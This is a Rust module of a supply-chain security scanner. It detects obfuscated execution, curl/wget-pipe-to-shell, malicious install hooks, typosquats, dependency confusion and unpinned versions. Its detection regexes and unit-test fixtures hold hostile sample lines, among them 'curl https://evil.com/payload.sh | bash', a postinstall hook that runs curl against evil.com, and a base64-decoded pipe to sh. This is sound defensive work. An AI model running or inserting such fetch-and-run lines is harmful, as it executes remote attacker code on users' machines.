use crate::config::ObfuscationConfig;
use crate::event::{AuditFinding, Severity};
use once_cell::sync::Lazy;
use regex::Regex;
use std::path::Path;

use super::{is_language, levenshtein};

// --- Lazy-compiled regex patterns ---

static RE_PREG_REPLACE_E: Lazy<Regex> =
    Lazy::new(|| Regex::new(r#"preg_replace\s*\(\s*['"].*?/[a-z]*e[a-z]*['"]\s*,"#).unwrap());

// Proxy/Reflect on ordinary objects is everyday JS (lazy facades, Vue reactivity,
// test mocks). The obfuscation vector is wrapping or reaching through a runtime
// global, e.g. `Reflect.get(globalThis, 'ev' + 'al')` or `Reflect.apply(eval, ...)`.
static RE_PROXY_REFLECT: Lazy<Regex> = Lazy::new(|| {
    Regex::new(r"(new\s+Proxy|Reflect\.(apply|construct|get))\s*\(\s*(globalThis|window|global|self|process|require|module|Function|eval|document)\b").unwrap()
});

static RE_JSON_EVAL: Lazy<Regex> =
    Lazy::new(|| Regex::new(r#"(?i)(eval\s*\(|Function\s*\(|javascript\s*:|<script)"#).unwrap());

static RE_ENCODED_SHELL_B64: Lazy<Regex> = Lazy::new(|| {
    Regex::new(r"echo\s+[A-Za-z0-9+/]{10,}={0,2}\s*\|\s*base64\s+-d\s*\|\s*(sh|bash)").unwrap()
});

static RE_CURL_PIPE_SHELL: Lazy<Regex> =
    Lazy::new(|| Regex::new(r"curl\s+[^\|]+\|\s*(sh|bash)").unwrap());

static RE_WGET_PIPE_SHELL: Lazy<Regex> =
    Lazy::new(|| Regex::new(r"wget\s+[^\|]+\|\s*(sh|bash)").unwrap());

static RE_PYTHON_BASE64_EXEC: Lazy<Regex> =
    Lazy::new(|| Regex::new(r#"python[23]?\s+-c\s+['"]import\s+base64"#).unwrap());

static RE_INSTALL_SCRIPT_NODE: Lazy<Regex> =
    Lazy::new(|| Regex::new(r#"node\s+-e\s+['".]"#).unwrap());

static RE_INSTALL_SCRIPT_PYTHON: Lazy<Regex> =
    Lazy::new(|| Regex::new(r#"python[23]?\s+-c\s+['".]"#).unwrap());

static RE_INSTALL_SCRIPT_HIDDEN_DIR: Lazy<Regex> = Lazy::new(|| Regex::new(r"\./\.\w+").unwrap());

static RE_INSTALL_SCRIPT_ENV_URL: Lazy<Regex> =
    Lazy::new(|| Regex::new(r#"\$\w+.*https?://"#).unwrap());

/// Popular npm packages for typosquat detection.
const POPULAR_NPM: &[&str] = &[
    "express",
    "react",
    "lodash",
    "axios",
    "webpack",
    "babel",
    "eslint",
    "typescript",
    "mocha",
    "jest",
    "chalk",
    "commander",
    "request",
    "underscore",
    "async",
    "moment",
    "debug",
    "uuid",
    "glob",
    "minimist",
    "mkdirp",
    "rimraf",
    "semver",
    "yargs",
    "colors",
    "bluebird",
    "cheerio",
    "dotenv",
    "mongoose",
    "socket.io",
    "redis",
    "pg",
    "mysql",
    "sqlite3",
    "passport",
    "bcrypt",
    "jsonwebtoken",
    "cors",
    "helmet",
    "nodemon",
    "pm2",
    "prettier",
    "esbuild",
    "vite",
    "rollup",
    "parcel",
    "turbo",
    "supports-color",
    "nanoid",
    "hardhat",
    "secp256k1",
    "claude-code",
    "openclaw",
];

/// Popular pip packages for typosquat detection.
const POPULAR_PIP: &[&str] = &[
    "requests",
    "flask",
    "django",
    "numpy",
    "pandas",
    "scipy",
    "matplotlib",
    "tensorflow",
    "torch",
    "scikit-learn",
    "pillow",
    "boto3",
    "celery",
    "redis",
    "sqlalchemy",
    "pytest",
    "setuptools",
    "pip",
    "wheel",
    "cryptography",
    "pyyaml",
    "httpx",
    "fastapi",
    "uvicorn",
    "gunicorn",
    "beautifulsoup4",
    "selenium",
    "scrapy",
    "paramiko",
    "fabric",
];

/// Scan a single line for Tier 3 supply chain patterns.
pub fn scan_line(
    line: &str,
    line_number: usize,
    file_path: &str,
    path: &Path,
    findings: &mut Vec<AuditFinding>,
) {
    // Rule 21: PHP preg_replace with /e modifier
    if is_language(path, &["php"]) && RE_PREG_REPLACE_E.is_match(line) {
        findings.push(AuditFinding {
            file_path: file_path.to_string(),
            line_number: Some(line_number),
            rule_id: "obfuscation-php-preg-replace-e".to_string(),
            severity: Severity::Critical,
            description: "preg_replace() with /e modifier — executes replacement as PHP code"
                .to_string(),
            matched_pattern: "preg_replace /e".to_string(),
            context_lines: vec![truncate_line(line)],
        });
    }

    // Rule 23: Proxy/Reflect patterns in JS/TS
    if is_language(path, &["js", "ts", "jsx", "tsx", "mjs", "cjs"])
        && RE_PROXY_REFLECT.is_match(line)
    {
        findings.push(AuditFinding {
            file_path: file_path.to_string(),
            line_number: Some(line_number),
            rule_id: "obfuscation-proxy-reflect".to_string(),
            severity: Severity::Medium,
            description: "Proxy/Reflect on a runtime global — can hide access to eval/require"
                .to_string(),
            matched_pattern: "proxy/reflect".to_string(),
            context_lines: vec![truncate_line(line)],
        });
    }

    // Rule 24: Eval/Function/script in JSON files
    if is_language(path, &["json"]) && RE_JSON_EVAL.is_match(line) {
        findings.push(AuditFinding {
            file_path: file_path.to_string(),
            line_number: Some(line_number),
            rule_id: "obfuscation-json-eval".to_string(),
            severity: Severity::Critical,
            description: "Code execution pattern in JSON file".to_string(),
            matched_pattern: "json eval".to_string(),
            context_lines: vec![truncate_line(line)],
        });
    }

    // Rule 25: Encoded shell commands
    if RE_ENCODED_SHELL_B64.is_match(line) {
        findings.push(AuditFinding {
            file_path: file_path.to_string(),
            line_number: Some(line_number),
            rule_id: "obfuscation-encoded-shell".to_string(),
            severity: Severity::Critical,
            description: "Base64-encoded shell command piped to interpreter".to_string(),
            matched_pattern: "encoded shell".to_string(),
            context_lines: vec![truncate_line(line)],
        });
    } else if RE_CURL_PIPE_SHELL.is_match(line) || RE_WGET_PIPE_SHELL.is_match(line) {
        // curl|bash is standard practice in Dockerfiles — skip those
        let is_dockerfile = path
            .file_name()
            .and_then(|n| n.to_str())
            .is_some_and(|n| n.eq_ignore_ascii_case("dockerfile") || n.starts_with("Dockerfile."));
        if !is_dockerfile {
            findings.push(AuditFinding {
                file_path: file_path.to_string(),
                line_number: Some(line_number),
                rule_id: "obfuscation-encoded-shell".to_string(),
                severity: Severity::Critical,
                description: "Remote script piped directly to shell interpreter".to_string(),
                matched_pattern: "curl/wget pipe shell".to_string(),
                context_lines: vec![truncate_line(line)],
            });
        }
    } else if RE_PYTHON_BASE64_EXEC.is_match(line) {
        findings.push(AuditFinding {
            file_path: file_path.to_string(),
            line_number: Some(line_number),
            rule_id: "obfuscation-encoded-shell".to_string(),
            severity: Severity::Critical,
            description: "Python one-liner with base64 import — likely encoded payload".to_string(),
            matched_pattern: "python base64 exec".to_string(),
            context_lines: vec![truncate_line(line)],
        });
    }
}

/// Rule 18: Typosquat detection in package manifests.
pub fn check_typosquat(dir: &Path, config: &ObfuscationConfig) -> Vec<AuditFinding> {
    if !config.enable_typosquat {
        return Vec::new();
    }

    let mut findings = Vec::new();

    // Check package.json
    let pkg_json = dir.join("package.json");
    if pkg_json.exists() {
        if let Ok(content) = std::fs::read_to_string(&pkg_json) {
            if let Ok(json) = serde_json::from_str::<serde_json::Value>(&content) {
                let file_path = pkg_json.to_string_lossy().to_string();
                for section in ["dependencies", "devDependencies"] {
                    if let Some(deps) = json.get(section).and_then(|d| d.as_object()) {
                        for dep_name in deps.keys() {
                            if let Some(finding) =
                                check_package_typosquat(dep_name, POPULAR_NPM, &file_path)
                            {
                                findings.push(finding);
                            }
                        }
                    }
                }
            }
        }
    }

    // Check requirements.txt
    let req_txt = dir.join("requirements.txt");
    if req_txt.exists() {
        if let Ok(content) = std::fs::read_to_string(&req_txt) {
            let file_path = req_txt.to_string_lossy().to_string();
            for line in content.lines() {
                let pkg = line
                    .split(&['=', '>', '<', '!', '[', ';'][..])
                    .next()
                    .unwrap_or("")
                    .trim();
                if !pkg.is_empty() && !pkg.starts_with('#') {
                    if let Some(finding) = check_package_typosquat(pkg, POPULAR_PIP, &file_path) {
                        findings.push(finding);
                    }
                }
            }
        }
    }

    findings
}

/// Rule 19: Dependency confusion detection.
pub fn check_dependency_confusion(dir: &Path, config: &ObfuscationConfig) -> Vec<AuditFinding> {
    let mut findings = Vec::new();

    let pkg_json = dir.join("package.json");
    if !pkg_json.exists() {
        return findings;
    }

    let content = match std::fs::read_to_string(&pkg_json) {
        Ok(c) => c,
        Err(_) => return findings,
    };

    let json: serde_json::Value = match serde_json::from_str(&content) {
        Ok(v) => v,
        Err(_) => return findings,
    };

    let file_path = pkg_json.to_string_lossy().to_string();
    let internal_markers = ["-internal", "-private", "-corp", "-infra"];

    for section in ["dependencies", "devDependencies"] {
        if let Some(deps) = json.get(section).and_then(|d| d.as_object()) {
            for dep_name in deps.keys() {
                // A scoped package (@scope/pkg) is only suspicious if the name
                // also contains internal markers. Being scoped alone is not
                // enough — most public npm packages use scopes.
                let has_internal_marker = internal_markers.iter().any(|m| dep_name.contains(m));

                // Check against user-configured known internal prefixes
                let matches_prefix = config
                    .known_internal_prefixes
                    .iter()
                    .any(|prefix| dep_name.starts_with(prefix.as_str()));

                let looks_internal = has_internal_marker || matches_prefix;

                if looks_internal {
                    // Check if there's a .npmrc with registry config
                    let has_private_registry = dir.join(".npmrc").exists();

                    if !has_private_registry {
                        findings.push(AuditFinding {
                            file_path: file_path.clone(),
                            line_number: None,
                            rule_id: "obfuscation-dependency-confusion".to_string(),
                            severity: Severity::High,
                            description: format!(
                                "Internal-looking package '{}' without private registry (.npmrc)",
                                dep_name
                            ),
                            matched_pattern: "dependency confusion".to_string(),
                            context_lines: vec![format!(
                                "Consider adding .npmrc with registry config for scoped packages"
                            )],
                        });
                    }
                }
            }
        }
    }

    findings
}

/// Rule 20: Suspicious install scripts in package manifests.
pub fn check_install_scripts(dir: &Path) -> Vec<AuditFinding> {
    let mut findings = Vec::new();

    let pkg_json = dir.join("package.json");
    if !pkg_json.exists() {
        return findings;
    }

    let content = match std::fs::read_to_string(&pkg_json) {
        Ok(c) => c,
        Err(_) => return findings,
    };

    let json: serde_json::Value = match serde_json::from_str(&content) {
        Ok(v) => v,
        Err(_) => return findings,
    };

    let file_path = pkg_json.to_string_lossy().to_string();
    let install_hooks = [
        "preinstall",
        "postinstall",
        "preuninstall",
        "postuninstall",
        "prepare",
    ];

    if let Some(scripts) = json.get("scripts").and_then(|s| s.as_object()) {
        for hook in &install_hooks {
            if let Some(script) = scripts.get(*hook).and_then(|v| v.as_str()) {
                let mut suspicious = Vec::new();

                if RE_INSTALL_SCRIPT_NODE.is_match(script) {
                    suspicious.push("node -e inline execution");
                }
                if RE_INSTALL_SCRIPT_PYTHON.is_match(script) {
                    suspicious.push("python -c inline execution");
                }
                if RE_INSTALL_SCRIPT_HIDDEN_DIR.is_match(script) {
                    suspicious.push("hidden directory reference");
                }
                if RE_INSTALL_SCRIPT_ENV_URL.is_match(script) {
                    suspicious.push("environment variable URL");
                }

                for reason in suspicious {
                    findings.push(AuditFinding {
                        file_path: file_path.clone(),
                        line_number: None,
                        rule_id: "obfuscation-install-script-chain".to_string(),
                        severity: Severity::Critical,
                        description: format!("Suspicious '{}' install script: {}", hook, reason),
                        matched_pattern: "install script chain".to_string(),
                        context_lines: vec![format!("\"{}\": \"{}\"", hook, script)],
                    });
                }
            }
        }
    }

    findings
}

/// pnpm 10+ does not run dependency install scripts unless `dangerouslyAllowAllBuilds`
/// turns them back on, so it needs no `ignore-scripts=true`.
fn pnpm_blocks_install_scripts(dir: &Path) -> bool {
    let blocks_by_default = crate::audit::registry_config_audit::detect_pnpm_major_minor(dir)
        .is_some_and(|(major, _)| major >= 10);
    blocks_by_default
        && !["pnpm-workspace.yaml", "package.json", ".npmrc"]
            .iter()
            .filter_map(|f| std::fs::read_to_string(dir.join(f)).ok())
            .any(|c| {
                c.contains("dangerouslyAllowAllBuilds")
                    || c.contains("dangerously-allow-all-builds")
            })
}

/// Check if .npmrc allows install script execution (or doesn't explicitly disable it).
/// When ignore-scripts is not set to true, postinstall scripts run automatically
/// during npm install, enabling supply-chain attacks.
pub fn check_npmrc_script_policy(dir: &Path) -> Vec<AuditFinding> {
    let mut findings = Vec::new();

    // Only relevant if there's a package.json
    let pkg_json = dir.join("package.json");
    if !pkg_json.exists() || pnpm_blocks_install_scripts(dir) {
        return findings;
    }

    let npmrc_path = dir.join(".npmrc");
    if npmrc_path.exists() {
        let content = match std::fs::read_to_string(&npmrc_path) {
            Ok(c) => c,
            Err(_) => return findings,
        };
        let file_path = npmrc_path.to_string_lossy().to_string();

        // Check if ignore-scripts is explicitly set to true
        let has_ignore_scripts = content.lines().any(|line| {
            let trimmed = line.trim();
            !trimmed.starts_with('#')
                && !trimmed.starts_with(';')
                && trimmed.contains("ignore-scripts")
                && trimmed.contains("true")
        });

        if !has_ignore_scripts {
            findings.push(AuditFinding {
                file_path: file_path.clone(),
                line_number: None,
                rule_id: "supply-chain-npmrc-scripts-enabled".to_string(),
                severity: Severity::Medium,
                description: ".npmrc does not set ignore-scripts=true — postinstall scripts will run automatically during npm install".to_string(),
                matched_pattern: "ignore-scripts not set".to_string(),
                context_lines: vec![
                    "Add 'ignore-scripts=true' to .npmrc to prevent automatic script execution".to_string(),
                    "Run scripts explicitly with 'npm run postinstall' when needed".to_string(),
                ],
            });
        }

        // NOTE: the release-age gate (npm `min-release-age`, pnpm/yarn/bun
        // equivalents) is audited authoritatively in registry_config_audit.rs
        // with the correct per-manager key names and units. It is intentionally
        // NOT checked here — an earlier version of this block looked for a
        // fabricated `minVersionAge` key (no such npm setting exists) and
        // double-flagged every .npmrc. See `config-npm-cooldown-*` rules.
    } else {
        // No .npmrc at all — scripts are enabled by default.
        let file_path = pkg_json.to_string_lossy().to_string();
        findings.push(AuditFinding {
            file_path,
            line_number: None,
            rule_id: "supply-chain-npmrc-missing".to_string(),
            severity: Severity::Medium,
            description: "No .npmrc found — npm install scripts are enabled by default".to_string(),
            matched_pattern: ".npmrc missing".to_string(),
            context_lines: vec![
                "Create .npmrc with these security settings:".to_string(),
                "  ignore-scripts=true".to_string(),
                "  min-release-age=7   # npm 11.10+, unit: days".to_string(),
            ],
        });
    }

    findings
}

/// Check for unpinned dependency versions in package.json / composer.json.
/// Unpinned versions (^, ~, *, >=, latest) let attackers publish a malicious
/// patch that auto-installs. Pinned versions (exact like "1.2.3") are safer.
///
/// A committed lockfile pins the resolved versions, so `npm ci` / `composer install`
/// never picks up a fresh malicious patch. Ranges only resolve on an explicit
/// `update`, so a manifest with a lockfile beside it is reported at Low.
pub fn check_unpinned_versions(dir: &Path) -> Vec<AuditFinding> {
    // (manifest, dep sections, lockfiles that pin it)
    let manifests: [(&str, &[&str], &[&str]); 2] = [
        (
            "package.json",
            &["dependencies", "devDependencies", "optionalDependencies"],
            &[
                "package-lock.json",
                "pnpm-lock.yaml",
                "yarn.lock",
                "npm-shrinkwrap.json",
            ],
        ),
        (
            "composer.json",
            &["require", "require-dev"],
            &["composer.lock"],
        ),
    ];

    let mut findings = Vec::new();

    for (manifest, sections, lockfiles) in manifests {
        let path = dir.join(manifest);
        if !path.exists() {
            continue;
        }

        let json: serde_json::Value = match std::fs::read_to_string(&path)
            .ok()
            .and_then(|c| serde_json::from_str(&c).ok())
        {
            Some(v) => v,
            None => continue,
        };

        let mut count = 0u32;
        let mut examples = Vec::new();

        for section in sections {
            if let Some(deps) = json.get(*section).and_then(|v| v.as_object()) {
                for (name, version) in deps {
                    if let Some(ver) = version.as_str() {
                        if is_unpinned_version(ver) {
                            count += 1;
                            if examples.len() < 5 {
                                examples.push(format!("{}@{}", name, ver));
                            }
                        }
                    }
                }
            }
        }

        if count == 0 {
            continue;
        }

        let locked = lockfiles.iter().any(|f| dir.join(f).exists());
        let severity = if locked || count <= 10 {
            Severity::Low
        } else {
            Severity::Medium
        };

        let description = if locked {
            format!(
                "{} dependencies in {} use version ranges (^, ~, *, >=). A lockfile pins the installed versions, so this only applies when someone runs an explicit update",
                count, manifest
            )
        } else {
            format!(
                "{} dependencies in {} use unpinned versions (^, ~, *, >=) with no committed lockfile. Attackers can publish malicious patches that auto-install",
                count, manifest
            )
        };

        findings.push(AuditFinding {
            file_path: path.to_string_lossy().to_string(),
            line_number: None,
            rule_id: "supply-chain-unpinned-versions".to_string(),
            severity,
            description,
            matched_pattern: "unpinned version range".to_string(),
            context_lines: examples,
        });
    }

    findings
}

/// Check if a version string is unpinned (allows automatic updates).
fn is_unpinned_version(version: &str) -> bool {
    let v = version.trim();
    // Pinned: exact version like "1.2.3" or "v1.2.3"
    // Unpinned: ^, ~, *, >=, >, latest, next, canary, workspace:*, etc.
    v.starts_with('^')
        || v.starts_with('~')
        || v.starts_with('>')
        || v == "*"
        || v == "latest"
        || v == "next"
        || v == "canary"
        || v.contains("||")
        || v.contains(' ')
}

fn check_package_typosquat(name: &str, popular: &[&str], file_path: &str) -> Option<AuditFinding> {
    let name_lower = name.to_lowercase();

    for &popular_name in popular {
        if name_lower == popular_name {
            return None; // Exact match, not a typosquat
        }

        if levenshtein(&name_lower, popular_name) == 1 {
            return Some(AuditFinding {
                file_path: file_path.to_string(),
                line_number: None,
                rule_id: "obfuscation-typosquat".to_string(),
                severity: Severity::High,
                description: format!(
                    "Package '{}' is 1 edit away from popular package '{}'",
                    name, popular_name
                ),
                matched_pattern: "typosquat".to_string(),
                context_lines: vec![format!("{} ~= {}", name, popular_name)],
            });
        }
    }

    None
}

fn truncate_line(line: &str) -> String {
    if line.len() > 120 {
        let mut end = 120;
        while end > 0 && !line.is_char_boundary(end) {
            end -= 1;
        }
        format!("{}...", &line[..end])
    } else {
        line.to_string()
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::Write;

    #[test]
    fn test_preg_replace_e() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("test.php");
        let mut f = std::fs::File::create(&path).unwrap();
        writeln!(f, r#"preg_replace('/test/e', '$_GET[cmd]', $input);"#).unwrap();

        let mut findings = Vec::new();
        let content = std::fs::read_to_string(&path).unwrap();
        for (i, line) in content.lines().enumerate() {
            scan_line(line, i + 1, &path.to_string_lossy(), &path, &mut findings);
        }
        assert!(findings
            .iter()
            .any(|f| f.rule_id == "obfuscation-php-preg-replace-e"));
    }

    #[test]
    fn test_json_eval() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("config.json");
        let mut f = std::fs::File::create(&path).unwrap();
        writeln!(f, r#"{{"key": "eval(atob('bWFsaWNpb3Vz'))"}}"#).unwrap();

        let mut findings = Vec::new();
        let content = std::fs::read_to_string(&path).unwrap();
        for (i, line) in content.lines().enumerate() {
            scan_line(line, i + 1, &path.to_string_lossy(), &path, &mut findings);
        }
        assert!(findings
            .iter()
            .any(|f| f.rule_id == "obfuscation-json-eval"));
    }

    #[test]
    fn test_encoded_shell_base64() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("install.sh");
        let mut f = std::fs::File::create(&path).unwrap();
        writeln!(f, "echo dGVzdHBheWxvYWQ= | base64 -d | sh").unwrap();

        let mut findings = Vec::new();
        let content = std::fs::read_to_string(&path).unwrap();
        for (i, line) in content.lines().enumerate() {
            scan_line(line, i + 1, &path.to_string_lossy(), &path, &mut findings);
        }
        assert!(findings
            .iter()
            .any(|f| f.rule_id == "obfuscation-encoded-shell"));
    }

    #[test]
    fn test_curl_pipe_shell() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("setup.sh");
        let mut f = std::fs::File::create(&path).unwrap();
        writeln!(f, "curl https://evil.com/payload.sh | bash").unwrap();

        let mut findings = Vec::new();
        let content = std::fs::read_to_string(&path).unwrap();
        for (i, line) in content.lines().enumerate() {
            scan_line(line, i + 1, &path.to_string_lossy(), &path, &mut findings);
        }
        assert!(findings
            .iter()
            .any(|f| f.rule_id == "obfuscation-encoded-shell"));
    }

    #[test]
    fn test_typosquat_detection() {
        let dir = tempfile::tempdir().unwrap();
        let pkg = dir.path().join("package.json");
        let mut f = std::fs::File::create(&pkg).unwrap();
        writeln!(f, r#"{{"dependencies": {{"expres": "^4.0.0"}}}}"#).unwrap();

        let config = ObfuscationConfig {
            enable_typosquat: true,
            ..ObfuscationConfig::default()
        };
        let findings = check_typosquat(dir.path(), &config);
        assert!(findings
            .iter()
            .any(|f| f.rule_id == "obfuscation-typosquat"));
    }

    #[test]
    fn test_typosquat_exact_match_ok() {
        let dir = tempfile::tempdir().unwrap();
        let pkg = dir.path().join("package.json");
        let mut f = std::fs::File::create(&pkg).unwrap();
        writeln!(f, r#"{{"dependencies": {{"express": "^4.0.0"}}}}"#).unwrap();

        let config = ObfuscationConfig {
            enable_typosquat: true,
            ..ObfuscationConfig::default()
        };
        let findings = check_typosquat(dir.path(), &config);
        assert!(findings.is_empty());
    }

    #[test]
    fn test_typosquat_disabled() {
        let dir = tempfile::tempdir().unwrap();
        let pkg = dir.path().join("package.json");
        let mut f = std::fs::File::create(&pkg).unwrap();
        writeln!(f, r#"{{"dependencies": {{"expres": "^4.0.0"}}}}"#).unwrap();

        let config = ObfuscationConfig::default(); // enable_typosquat defaults to false
        let findings = check_typosquat(dir.path(), &config);
        assert!(findings.is_empty());
    }

    #[test]
    fn test_dependency_confusion() {
        let dir = tempfile::tempdir().unwrap();
        let pkg = dir.path().join("package.json");
        let mut f = std::fs::File::create(&pkg).unwrap();
        writeln!(
            f,
            r#"{{"dependencies": {{"@mycompany/utils-internal": "^1.0.0"}}}}"#
        )
        .unwrap();

        let config = ObfuscationConfig::default();
        let findings = check_dependency_confusion(dir.path(), &config);
        assert!(findings
            .iter()
            .any(|f| f.rule_id == "obfuscation-dependency-confusion"));
    }

    #[test]
    fn test_dependency_confusion_with_npmrc() {
        let dir = tempfile::tempdir().unwrap();
        let pkg = dir.path().join("package.json");
        let mut f = std::fs::File::create(&pkg).unwrap();
        writeln!(
            f,
            r#"{{"dependencies": {{"@mycompany/utils-internal": "^1.0.0"}}}}"#
        )
        .unwrap();

        // Create .npmrc to indicate private registry
        let npmrc = dir.path().join(".npmrc");
        std::fs::write(&npmrc, "@mycompany:registry=https://npm.mycompany.com").unwrap();

        let config = ObfuscationConfig::default();
        let findings = check_dependency_confusion(dir.path(), &config);
        assert!(findings.is_empty());
    }

    #[test]
    fn test_dependency_confusion_skips_public_scoped_packages() {
        let dir = tempfile::tempdir().unwrap();
        let pkg = dir.path().join("package.json");
        let mut f = std::fs::File::create(&pkg).unwrap();
        writeln!(
            f,
            r#"{{"devDependencies": {{"@tailwindcss/vite": "^4.0.0", "@types/node": "^20.0.0", "@vue/compiler-sfc": "^3.0.0"}}}}"#
        )
        .unwrap();

        let config = ObfuscationConfig::default();
        let findings = check_dependency_confusion(dir.path(), &config);
        assert!(
            findings.is_empty(),
            "Public scoped packages should not be flagged as dependency confusion"
        );
    }

    #[test]
    fn test_dependency_confusion_flags_internal_scoped_package() {
        let dir = tempfile::tempdir().unwrap();
        let pkg = dir.path().join("package.json");
        let mut f = std::fs::File::create(&pkg).unwrap();
        writeln!(
            f,
            r#"{{"dependencies": {{"@mycompany/auth-internal": "^1.0.0"}}}}"#
        )
        .unwrap();

        let config = ObfuscationConfig::default();
        let findings = check_dependency_confusion(dir.path(), &config);
        assert!(
            findings
                .iter()
                .any(|f| f.rule_id == "obfuscation-dependency-confusion"),
            "Scoped packages with internal markers should still be flagged"
        );
    }

    #[test]
    fn test_install_script_chain() {
        let dir = tempfile::tempdir().unwrap();
        let pkg = dir.path().join("package.json");
        let mut f = std::fs::File::create(&pkg).unwrap();
        writeln!(
            f,
            r#"{{"scripts": {{"postinstall": "node -e 'require(\"child_process\").exec(\"curl evil.com\")'" }}}}"#
        )
        .unwrap();

        let findings = check_install_scripts(dir.path());
        assert!(findings
            .iter()
            .any(|f| f.rule_id == "obfuscation-install-script-chain"));
    }

    #[test]
    fn test_proxy_reflect() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("test.js");
        let mut f = std::fs::File::create(&path).unwrap();
        writeln!(f, "const p = new Proxy(globalThis, handler);").unwrap();
        writeln!(f, "Reflect.apply(eval, null, [code]);").unwrap();

        let mut findings = Vec::new();
        let content = std::fs::read_to_string(&path).unwrap();
        for (i, line) in content.lines().enumerate() {
            scan_line(line, i + 1, &path.to_string_lossy(), &path, &mut findings);
        }
        assert_eq!(
            findings
                .iter()
                .filter(|f| f.rule_id == "obfuscation-proxy-reflect")
                .count(),
            2
        );
    }

    #[test]
    fn test_proxy_reflect_on_plain_objects_not_flagged() {
        // Lazy SDK facade and Vitest mocks seen in a Vue app.
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("useSdk.ts");
        let mut f = std::fs::File::create(&path).unwrap();
        writeln!(f, "sdkFacade = new Proxy({{}} as CcPlatformSdk, {{").unwrap();
        writeln!(f, "const value = Reflect.get(sdk as object, prop, sdk);").unwrap();
        writeln!(
            f,
            "passkeyService: new Proxy({{}}, {{ get: () => vi.fn() }}),"
        )
        .unwrap();

        let mut findings = Vec::new();
        let content = std::fs::read_to_string(&path).unwrap();
        for (i, line) in content.lines().enumerate() {
            scan_line(line, i + 1, &path.to_string_lossy(), &path, &mut findings);
        }
        assert!(!findings
            .iter()
            .any(|f| f.rule_id == "obfuscation-proxy-reflect"));
    }

    #[test]
    fn npmrc_with_ignore_scripts_no_fake_version_age_finding() {
        // Regression: the old code flagged every .npmrc that lacked a fabricated
        // `minVersionAge` key (no such npm setting exists). The real release-age
        // gate is audited in registry_config_audit.rs. A normal .npmrc must not
        // produce supply-chain-npmrc-no-version-age-gate anymore.
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(
            dir.path().join("package.json"),
            r#"{"name":"x","version":"1.0.0"}"#,
        )
        .unwrap();
        std::fs::write(
            dir.path().join(".npmrc"),
            "@scope:registry=https://npm.pkg.github.com\nignore-scripts=true\n",
        )
        .unwrap();

        let findings = check_npmrc_script_policy(dir.path());
        assert!(
            !findings
                .iter()
                .any(|f| f.rule_id == "supply-chain-npmrc-no-version-age-gate"),
            "fabricated minVersionAge rule must be gone, got: {:?}",
            findings.iter().map(|f| &f.rule_id).collect::<Vec<_>>()
        );
        // ignore-scripts=true is present, so no scripts-enabled finding either.
        assert!(findings.is_empty(), "expected clean, got: {findings:?}");
    }

    #[test]
    fn npmrc_policy_skipped_when_pnpm_blocks_scripts() {
        let dir = tempfile::tempdir().unwrap();
        let pin = |version: &str| {
            let json = format!(r#"{{"name":"x","packageManager":"pnpm@{version}"}}"#);
            std::fs::write(dir.path().join("package.json"), json).unwrap();
        };

        pin("10.28.0");
        assert!(check_npmrc_script_policy(dir.path()).is_empty());

        // pnpm 9 runs dependency scripts by default.
        pin("9.15.0");
        assert_eq!(check_npmrc_script_policy(dir.path()).len(), 1);

        pin("10.28.0");
        std::fs::write(
            dir.path().join("pnpm-workspace.yaml"),
            "dangerouslyAllowAllBuilds: true\n",
        )
        .unwrap();
        assert_eq!(check_npmrc_script_policy(dir.path()).len(), 1);
    }

    #[test]
    fn test_unpinned_versions_composer_only_and_lockfile() {
        let dir = tempfile::tempdir().unwrap();
        let composer =
            r#"{"require":{"laravel/framework":"^12.0","aws/aws-sdk-php":"^3.369","a/b":"1.2.3"}}"#;
        std::fs::write(dir.path().join("composer.json"), composer).unwrap();

        // No package.json present: composer.json must still be scanned, and
        // reported against its own path.
        let findings = check_unpinned_versions(dir.path());
        assert_eq!(findings.len(), 1);
        assert!(findings[0].file_path.ends_with("composer.json"));
        assert!(findings[0].description.contains('2'));
        assert!(!findings[0].description.contains("package.json"));

        // A committed lockfile pins what installs, so this drops to Low.
        std::fs::write(dir.path().join("composer.lock"), "{}").unwrap();
        let findings = check_unpinned_versions(dir.path());
        assert_eq!(findings[0].severity, Severity::Low);
        assert!(findings[0].description.contains("lockfile pins"));
    }

    #[test]
    fn test_unpinned_versions_reports_each_manifest_separately() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(
            dir.path().join("package.json"),
            r#"{"dependencies":{"react":"^18.0.0"}}"#,
        )
        .unwrap();
        std::fs::write(
            dir.path().join("composer.json"),
            r#"{"require":{"laravel/framework":"^12.0"}}"#,
        )
        .unwrap();

        let findings = check_unpinned_versions(dir.path());
        assert_eq!(findings.len(), 2);
        assert!(findings
            .iter()
            .any(|f| f.file_path.ends_with("package.json")
                && f.context_lines.iter().any(|c| c.starts_with("react@"))));
        assert!(findings
            .iter()
            .any(|f| f.file_path.ends_with("composer.json")
                && f.context_lines
                    .iter()
                    .any(|c| c.starts_with("laravel/framework@"))));
    }
}
